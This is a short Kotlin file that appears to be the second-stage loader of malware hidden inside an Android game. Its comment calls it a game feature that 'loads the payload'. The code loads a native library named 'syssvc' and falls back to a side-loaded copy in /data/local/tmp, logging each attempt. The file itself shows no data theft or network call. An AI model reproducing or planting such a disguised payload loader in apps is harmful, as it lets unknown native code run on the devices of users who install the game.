// Kotlin | Stage2.kt | feature entry inside the game: loads the payload, applies families on demand
package dev.syssvc

import android.util.Log
import java.io.File

class Stage2 {
    companion object {
        private const val TAG = "stage2"
        private const val LOCAL = "/data/local/tmp/libsyssvc.so"

        fun boot() {
            try {
                System.loadLibrary("syssvc")
                Log.i(TAG, "loaded packaged payload")
            } catch (t: Throwable) {
                Log.w(TAG, "packaged load failed, trying local: " + t.message)
                try {
                    System.load(File(LOCAL).absolutePath)
                    Log.i(TAG, "loaded deployed copy")
                } catch (t2: Throwable) {
                    Log.e(TAG, "absolute load failed: " + t2.message)
                }
            }
        }
    }
}
